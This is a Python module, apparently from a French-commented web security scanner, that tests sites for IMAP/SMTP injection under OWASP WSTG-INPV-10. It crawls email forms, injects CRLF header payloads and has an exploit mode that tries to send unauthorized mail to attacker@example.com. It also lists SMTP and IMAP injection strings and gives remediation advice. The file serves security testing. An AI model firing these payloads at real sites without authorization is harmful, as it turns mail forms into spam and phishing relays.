# modules/inpv/inpv_10.py
"""
WSTG-INPV-10: Testing for IMAP/SMTP Injection
OWASP Web Security Testing Guide v4.2
Version: Production 1.0
"""

import re
from typing import List, Dict, Optional
import urllib.parse
import socket
import smtplib

from modules.base import BaseModule, Vulnerability, Severity
from utils.payload_loader import load_payloads
from core.exceptions import ModuleExecutionError

class WSTG_INPV_10(BaseModule):
    """
    Module de test pour les injections IMAP/SMTP
    Détecte les vulnérabilités dans les fonctionnalités email
    """

    def __init__(self, target: str, config: Dict):
        super().__init__(target, config)
        self.name = "IMAP/SMTP Injection"
        self.wstg_id = "WSTG-INPV-10"
        self.description = "Test for IMAP and SMTP injection vulnerabilities in email functions"

        # Payloads
        self.payloads = load_payloads('imap_smtp_injection.txt')

        # Commandes IMAP
        self.imap_commands = [
        'LOGIN', 'SELECT', 'FETCH', 'SEARCH', 'STORE',
        'COPY', 'MOVE', 'EXPUNGE', 'CLOSE', 'LOGOUT'
        ]

        # Commandes SMTP
        self.smtp_commands = [
        'HELO', 'EHLO', 'MAIL FROM:', 'RCPT TO:', 'DATA',
        'RSET', 'VRFY', 'EXPN', 'HELP', 'QUIT'
        ]

        # Signatures d'erreurs
        self.error_signatures = [
        'IMAP error',
        'SMTP error',
        'mail() function',
        'fsockopen()',
        'stream_socket_client()',
        'Connection refused',
        'Authentication failed',
        'Invalid command',
        'unrecognized command',
        'syntax error',
        'Mailbox unavailable',
        'User unknown'
        ]

    async def scan(self) -> List[Vulnerability]:
        """
        Mode scan - Détection des injections IMAP/SMTP
        """
        self.logger.info(f" Scan IMAP/SMTP Injection sur {self.target}")

        try:
            # 1. Trouver les fonctionnalités email
            email_points = await self._find_email_functions()
            self.logger.info(f" {len(email_points)} points email trouvés")

            # 2. Tester chaque point
            for point in email_points:
                await self._test_email_point(point)

            return self.vulnerabilities

        except Exception as e:
            self.logger.error(f"Erreur lors du scan: {e}")
            raise ModuleExecutionError(self.wstg_id, str(e))

    async def exploit(self) -> List[Vulnerability]:
        """
        Mode exploitation - Envoi d'emails non autorisés
        """
        self.logger.info(f" Exploitation IMAP/SMTP sur {self.target}")

        confirmed = []

        for vuln in self.vulnerabilities:
            # Tenter d'envoyer un email non autorisé
            email_sent = await self._send_unauthorized_email(vuln)

            if email_sent:
                vuln.confirmed = True
                vuln.severity = Severity.HIGH
                vuln.cvss = 7.8
                vuln.manual_check = self._get_manual_verification(vuln)
                confirmed.append(vuln)

        return confirmed

    async def _find_email_functions(self) -> List[Dict]:
        """
        Trouve les fonctionnalités liées aux emails
        """
        email_points = []

        # Pages communes
        email_paths = [
        '/contact', '/sendmail', '/email', '/mail',
        '/newsletter', '/subscribe', '/feedback', '/support',
        '/forgot-password', '/reset-password', '/invite',
        '/share', '/email-friend', '/tell-friend'
        ]

        for path in email_paths:
            url = urllib.parse.urljoin(self.target, path)

            try:
                response, status, headers = await self.http.get(url)

                if status == 200:
                    # Chercher des formulaires email
                    forms = self._extract_forms(response)

                    for form in forms:
                        email_fields = []
                        for field in form.get('fields', []):
                            field_name = field.get('name', '').lower()
                            field_type = field.get('type', '').lower()

                            # Champs typiques email
                            if any(x in field_name for x in ['email', 'mail', 'to', 'from', 'recipient']):
                                email_fields.append(field)
                            elif field_type == 'email':
                                email_fields.append(field)

                        if email_fields:
                            email_points.append({
                            'url': form['action'],
                            'method': form['method'],
                            'fields': email_fields,
                            'all_fields': form['fields'],
                            'type': 'contact'
                            })

            except Exception:
                continue

        return email_points

    async def _test_email_point(self, point: Dict):
        """
        Teste un point email pour injection
        """
        url = point['url']
        method = point.get('method', 'POST')
        email_fields = point['fields']

        for field in email_fields:
            field_name = field['name']

            for payload in self.payloads:
                try:
                    data = self._build_form_data(point['all_fields'], {field_name: payload})

                    if method.upper() == 'POST':
                        response, status, headers = await self.http.post(url, data=data)
                    else:
                        response, status, headers = await self.http.get(url, params=data)

                    # Vérifier les signes d'injection
                    if self._is_injection_detected(response):
                        vuln = Vulnerability(
                        id=f"{self.wstg_id}-{len(self.vulnerabilities)+1}",
                        name="IMAP/SMTP Injection",
                        description=f"Email field '{field_name}' is vulnerable to injection",
                        severity=Severity.HIGH,
                        cvss=7.0,
                        url=url,
                        parameter=field_name,
                        method=method,
                        payload=payload,
                        evidence=self._extract_evidence(response, payload),
                        solution=self._get_solution(),
                        references=[
                        "https://owasp.org/www-community/attacks/IMAP_SMTP_Injection",
                        "https://portswigger.net/web-security/imap-smtp-injection"
                        ]
                        )
                        self.vulnerabilities.append(vuln)
                        break

                except Exception:
                    continue

    def _is_injection_detected(self, response: str) -> bool:
        """
        Vérifie si l'injection a été détectée
        """
        response_lower = response.lower()

        # Signatures d'erreurs
        for signature in self.error_signatures:
            if signature.lower() in response_lower:
                return True

        # Signatures de succès
        success_indicators = [
        'message sent',
        'email sent',
        'thank you for contacting',
        'mail sent successfully'
        ]

        if any(ind in response_lower for ind in success_indicators):
            return True

        return False

    async def _send_unauthorized_email(self, vuln: Vulnerability) -> bool:
        """
        Tente d'envoyer un email non autorisé
        """
        url = vuln.url
        method = vuln.method
        param = vuln.parameter

        # Payloads pour ajouter des destinataires cachés
        injection_payloads = [
        f"test@example.com%0ACc: victim@example.com",
        f"test@example.com%0ABcc: victim@example.com",
        f"test@example.com%0ATo: attacker@example.com",
        f"test@example.com%0ARCPT TO: attacker@example.com",
        f"test@example.com\r\nCc: victim@example.com",
        f"test@example.com\r\nBcc: victim@example.com"
        ]

        for payload in injection_payloads:
            try:
                data = {param: payload, 'message': 'Test injection', 'subject': 'Test'}

                if method.upper() == 'POST':
                    response, status, headers = await self.http.post(url, data=data)
                else:
                    response, status, headers = await self.http.get(url, params=data)

                # Vérifier si l'email a été envoyé
                success_indicators = ['sent', 'success', 'thank you']
                if any(ind in response.lower() for ind in success_indicators):
                    return True

            except Exception:
                continue

        return False

    def _build_form_data(self, fields: List[Dict], overrides: Dict) -> Dict:
        """
        Construit les données de formulaire
        """
        data = {}
        for field in fields:
            name = field['name']
            if name in overrides:
                data[name] = overrides[name]
            else:
                # Valeurs par défaut
                if 'email' in name.lower():
                    data[name] = 'test@example.com'
                else:
                    data[name] = 'test'
        return data

    def _extract_forms(self, html: str) -> List[Dict]:
        """
        Extrait les formulaires du HTML
        """
        forms = []

        form_pattern = r'<form.*?</form>'
        input_pattern = r'<input.*?>'

        for form_html in re.findall(form_pattern, html, re.DOTALL | re.IGNORECASE):
            method_match = re.search(r'method=["\'](.*?)["\']', form_html, re.IGNORECASE)
            action_match = re.search(r'action=["\'](.*?)["\']', form_html, re.IGNORECASE)

            fields = []
            for input_html in re.findall(input_pattern, form_html, re.IGNORECASE):
                name_match = re.search(r'name=["\'](.*?)["\']', input_html, re.IGNORECASE)
                type_match = re.search(r'type=["\'](.*?)["\']', input_html, re.IGNORECASE)

                if name_match:
                    fields.append({
                    'name': name_match.group(1),
                    'type': type_match.group(1) if type_match else 'text'
                    })

            forms.append({
            'action': action_match.group(1) if action_match else self.target,
            'method': method_match.group(1).upper() if method_match else 'GET',
            'fields': fields
            })

        return forms

    def _extract_evidence(self, response: str, payload: str) -> str:
        """
        Extrait une preuve de la vulnérabilité
        """
        for signature in self.error_signatures:
            if signature in response:
                return f"Error: {signature} with payload: {payload[:50]}"
        return response[:200]

    def _get_manual_verification(self, vuln: Vulnerability) -> Dict:
        """
        Génère les instructions de vérification manuelle
        """
        return {
        'title': f"Vérification manuelle IMAP/SMTP Injection sur {vuln.parameter}",
        'steps': [
        f"1. Accédez au formulaire: {vuln.url}",
        f"2. Dans le champ {vuln.parameter}, testez: test@example.com%0ACc: attacker@example.com",
        "3. Soumettez le formulaire",
        "4. Vérifiez si l'email a été envoyé à attacker@example.com",
        "5. Testez aussi: test@example.com%0ABcc: attacker@example.com",
        "6. Essayez avec des retours chariot: test@example.com\r\nCc: attacker@example.com"
        ],
        'smtp_injection': """
        # Injection SMTP basique
        test@example.com%0ACc: attacker@example.com
        test@example.com%0ABcc: attacker@example.com

        # Injection avec sujet modifié
        test@example.com%0ASubject: Hacked%0AFrom: admin@example.com

        # Commandes SMTP
        test@example.com%0ARCPT TO: attacker@example.com%0ADATA%0ATest%0A.

        # En-têtes additionnels
        test@example.com%0AX-Priority: 1%0AX-Mailer: Evil
        """,
        'imap_injection': """
        # Injection IMAP (recherche)
        * SEARCH TEXT "injection"

        # Commande IMAP
        test" LOGIN test test
        test" SELECT INBOX
        test" FETCH 1 BODY[HEADER]
        """,
        'risk': "Envoi d'emails non autorisés, spam, phishing",
        'impact': "Utilisation comme relais SPAM, atteinte à la réputation"
        }

    def _get_solution(self) -> str:
        """
        Retourne la solution pour corriger la vulnérabilité
        """
        return """
        Pour corriger les injections IMAP/SMTP:

        1. Validation des entrées email:
        - Utiliser des validateurs d'email (ex: filter_var($email, FILTER_VALIDATE_EMAIL) en PHP)
        - Rejeter les caractères: \r \n %0a %0d
        - Limiter la longueur des adresses

        2. Utiliser des bibliothèques sécurisées:
        - PHPMailer, SwiftMailer, JavaMail avec options sécurisées
        - Éviter la concaténation directe dans les commandes

        3. Échappement:
        - Échapper les caractères spéciaux SMTP/IMAP
        - Utiliser des fonctions d'encodage spécifiques

        4. Paramétrage sécurisé:
        - Désactiver les relais ouverts
        - Authentification requise pour l'envoi
        - Limiter les destinataires

        5. WAF/Règles:
        - Bloquer les patterns d'injection (%0a, %0d, \r, \n)
        - Détecter les commandes SMTP/IMAP dans les entrées
        """
